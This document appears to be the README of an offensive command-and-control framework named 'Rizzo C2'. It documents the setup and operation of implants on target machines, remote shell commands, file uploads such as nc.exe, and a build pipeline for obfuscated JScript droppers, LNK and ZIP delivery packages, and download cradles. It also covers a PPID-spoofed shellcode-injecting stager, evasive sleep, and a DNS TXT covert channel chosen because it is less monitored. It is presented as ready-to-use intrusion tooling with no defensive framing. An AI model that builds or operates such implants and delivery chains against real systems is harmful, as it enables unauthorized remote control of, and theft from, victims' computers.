# Rizzo C2

A modular command and control framework: Node.js API server, Python CLI operator console, and a pluggable implant/stager ecosystem built by the integrated `build` pipeline.

---

## Architecture

```
Operator (rizzo-cli.py)
        │  HTTPS + cookie auth
        ▼
Rizzo API (index.js : 1337)  ←→  SQLite (db/nest.db)
        │
        │  plaintext  task_id:base64(payload)
        ▼
Station (station.py : 80/443)
        │
        │  AES-256-CBC encrypted over HTTP
        ▼
Implant (running on target)
```

- **Rizzo API** — Node.js/Fastify server. Manages rats, tasks, modules, and payload delivery. Runs on the C2 server.
- **Station** — Python HTTP proxy. Sits between Rizzo and the implant, handles AES-256-CBC encryption/decryption. Typically runs on port 80/443 behind a reverse proxy.
- **Implant** — Beacon agent running on the target. Checks in via HTTP GET, pulls encrypted tasks, executes them, POSTs encrypted output back.
- **Stager** — Loader that delivers the implant to the target process. Responsible for payload retrieval and execution.
- **rizzo-cli.py** — Interactive operator console. Connects to the Rizzo API from any machine with network access.

---

## Setup

### Requirements

- Node.js **18 or 20** (not 14 — `better-sqlite3` is a native addon compiled against the local Node ABI)
- npm (bundled with Node)
- Python **3.8+**

### Install

```bash
git clone <repo>
cd rizzo2-0
npm install
pip install -r requirements.txt
```

### First run

```bash
mkdir -p db
node index.js
```

The API listens on port **1337** by default. On first start it creates `db/nest.db` and loads all modules from `code_snippets/modules/`.

### Station

```bash
# Default port 80 (requires root or port forwarding)
sudo python3 station.py

# Custom port
python3 station.py --port 8080
```

### CLI

```bash
python3 rizzo-cli.py
```

On first run, connect to your Rizzo instance:

```
rizzo » config https://<your-c2-host> <api_key>
```

### Caddy (optional TLS reverse proxy)

```bash
sudo docker build -t caddy .
sudo docker run -v $PWD/Caddyfile:/etc/caddy/Caddyfile --network=host caddy:latest
```

### Building payloads (Rust implants / stagers, Windows x64)

| Tool | Purpose | Install |
|------|---------|---------|
| Rust + Cargo | Compile implant and stager | `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs \| sh` |
| `x86_64-pc-windows-gnu` target | Cross-compile for Windows | `rustup target add x86_64-pc-windows-gnu` |
| MinGW-w64 linker | Windows cross-compilation | `sudo apt install mingw-w64` |
| donut | PE → shellcode conversion | `sudo apt install donut` or Docker |

```bash
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh
source ~/.cargo/env
rustup target add x86_64-pc-windows-gnu
sudo apt install mingw-w64 donut
```

The Rust build pipeline is component-based. When you run `build stager` or `build implant`, the assembler discovers components from `code_snippets/`, merges their Cargo dependencies, generates a `Cargo.toml`, and compiles from a temporary build directory. No static source crates are maintained separately.

---

## CLI Quick Reference

```
rizzo » config https://<host> <api_key>   connect to Rizzo API
rizzo » rats                               list active rats (#  ID  User  Host  Status)
rizzo » use 0                              select rat by index
```

**Execution (requires active rat):**
```
shell                                      interactive shell session
command "whoami /all"                      fire-and-forget shell command
command "net localgroup administrators" -w wait for output
run 0                                      dispatch module by index (see: modules)
run 0 interval=60000                       dispatch module with parameters
sleep 30000                                update beacon sleep to 30s
upload /tmp/nc.exe "C:\Users\Public\nc.exe"
die                                        kill the implant
```

**Rats:**
```
rats                                       list all rats
use <# | rat_id>                           set active rat
kill                                       send die + delete active rat
kill 2                                     send die + delete rat #2
kill all                                   send die to every rat, delete all records
```

**Tasks:**
```
tasks                                      task history for active rat
output <task_id>                           full output of a task
```

**Resources:**
```
modules                                    list loaded modules (sets # for run)
modules sleep                              search by title
reload                                     reload modules from disk without restart
```

**Build:**
```
build                                      show current build config
build config                               edit key / IV / URL / imp_id
build all                                  compile stager + implant, run donut
build stager / implant                     individual compile steps
build jscript                              obfuscated JScript dropper
build lnk                                  LNK shortcut
build zip                                  full build packaged into ZIP
build deliver                              push stager download cradle to active rat
```

> `build all`, `build stager`, and `build implant` require the relevant toolchain to be installed. All other `build` subcommands (config, jscript, lnk, zip, deliver) work without it.

**Generate (interpreted language implants / stations):**
```
generate                                   list available generators
generate <language>                        assemble implant from component snippets
generate station <language>                assemble station from component snippets
```

---

## DNS Station Setup

The DNS TXT channel routes C2 traffic through DNS queries instead of HTTP. The implant encodes check-ins and task output as TXT queries; the station answers them and proxies to the Rizzo API.

### Infrastructure requirements

You need a domain with an NS record delegating a subdomain to your C2 server's IP. At your registrar or DNS provider:

```
c2.example.com.   NS   ns1.c2.example.com.
ns1.c2.example.com.  A  <your-c2-ip>
```

This tells recursive resolvers to forward all queries for `*.c2.example.com` directly to your server. Verify delegation is working before deploying:

```bash
dig TXT test.c2.example.com @8.8.8.8
# Should reach your server (NXDOMAIN or no answer is fine — just no SERVFAIL)
```

### Python dependencies

```bash
pip install dnslib requests pycryptodome
```

### Generate the station

```
rizzo » build config
  Station base URL → c2.example.com      ← bare domain, no http://

rizzo » generate station python
  → select: AES-256 crypto + DNS TXT channel
  → DNS C2 domain:  c2.example.com
  → Rizzo API URL:  http://127.0.0.1:1337
```

The assembled station script is written to `backdoors/stations/`.

### Run the station

Port 53 requires root or `CAP_NET_BIND_SERVICE`:

```bash
sudo python3 backdoors/stations/station_python_<timestamp>.py
```

To avoid running as root:

```bash
sudo setcap cap_net_bind_service=+ep $(which python3)
python3 backdoors/stations/station_python_<timestamp>.py
```

### Build the implant with the DNS channel

```
rizzo » build implant
  Channel: [0] HTTP WinHTTP  [1] DNS TXT
  Select → 1
```

The implant's `URL` config field is used as the DNS domain. Set it to the same domain used when generating the station (`build config` → Station base URL).

### Operational notes

- Beacon sleep intervals should be **30 seconds or higher** — DNS has more per-round-trip overhead than HTTP.
- Large task outputs are chunked across multiple TXT queries. Shell commands are fine; file uploads over DNS will be slow.
- The station holds partial output in memory until the end marker arrives. Implants that die mid-transmission leave orphaned sessions; these are harmless but accumulate until the station restarts.
- DNS traffic on port 53 is often less monitored than HTTP/S but is logged by most enterprise DNS resolvers. Consider using a registrar that supports short TTLs and rotating subdomains for longer engagements.

---

## Module System

Modules define what tasks the API can dispatch to implants. They live in `code_snippets/modules/<task_type>/<module_name>/` and consist of two files:

| File | Purpose |
|------|---------|
| `manifest.js` | Metadata: title, task_type, parameters |
| `TaskHandler.js` | `getTask()` formats the wire payload; `taskIO()` handles the implant response |

Wire format (all modules): `task_id:base64(payload)`

**Built-in modules:**

| Task Type | Title | Description |
|-----------|-------|-------------|
| `os_shell` | Shell Command | Execute a single shell command |
| `os_shell` | Shell Script | Execute a multi-line script |
| `tcp_proxy` | TCP Port Forwarding Proxy | Forward a port via the implant |
| `implant_control` | Sleep Config | Update the beacon sleep interval |
| `implant_control` | Die | Cleanly terminate the implant |
| `upload` | Upload | Push a file from the C2 to the target |

**Adding a module:** create the folder and two files, then run `reload` in the CLI.

---

## Implant Protocol

Implants communicate with the station over HTTP:

- `GET /?id=<rat_id>` — check in, receive encrypted task
- `POST /` — submit encrypted task output

The station decrypts inbound traffic and re-encrypts outbound. Rizzo speaks plaintext internally.

**Standard payload prefixes** (decoded after AES decryption by the implant):

| Prefix | Effect |
|--------|--------|
| `SLEEP:<ms>` | Update beacon sleep interval |
| `DIE` | Terminate the implant process |
| `UPLOAD:<b64(path)>:<b64(data)>` | Write a file to disk |
| *(anything else)* | Execute as a shell command |

The wire format is implementation-defined per implant — the prefixes above are the convention used by the included implants. Custom implants can define their own dispatch logic.

---

## Build Pipeline

The `build` CLI integrates a full payload build workflow:

1. `build config` — set AES key, IV, station URL, implant ID
2. `build all` — compile implant and stager, patch config into binaries, convert implant to shellcode
3. `build zip` — package everything into a delivery ZIP

Artifacts are written to `backdoors/` at the project root (gitignored):

| File | Description |
|------|-------------|
| `backdoors/stagers/stager_release.exe` | Patched stager |
| `backdoors/implant/implant_patched.exe` | Patched implant |
| `backdoors/implant/beacon.bin` | Shellcode payload |
| `backdoors/stagers/<name>.zip` | Delivery ZIP |
| `backdoors/stagers/<name>.js` | JScript dropper |
| `backdoors/implants/<name>` | Generated implant (interpreted languages) |
| `backdoors/stations/<name>` | Generated station (interpreted languages) |

---

## Code Snippets Reference

`code_snippets/` is the component library the build pipeline assembles from. Each component lives in its own directory with a `manifest.js` (metadata + Cargo dependencies) and a source file.

**Implant components** (assembled in order: config → crypto → channel → sleep → execution → main):

```
implants_and_stations/
  Rust/
    channel/http_winhttp/      WinHTTP beacon channel
    crypto/aes_256_cbc/        AES-256-CBC encrypt/decrypt
    execution/os_shell/        Command dispatch
    sleep/wfso_evasive/        Evasive sleep via WaitForSingleObject
    config/magic_patch/        Binary config patching (RIZZOCFG block)
    main/beacon_loop/          Full beacon loop

stagers/
  Rust/exe/process_injection/  PPID-spoofed stager with shellcode injection
```

Adding a new component is as simple as creating a new directory under the appropriate component type with a `manifest.js` and source file. The assembler picks it up automatically and presents it as a selectable option at build time.
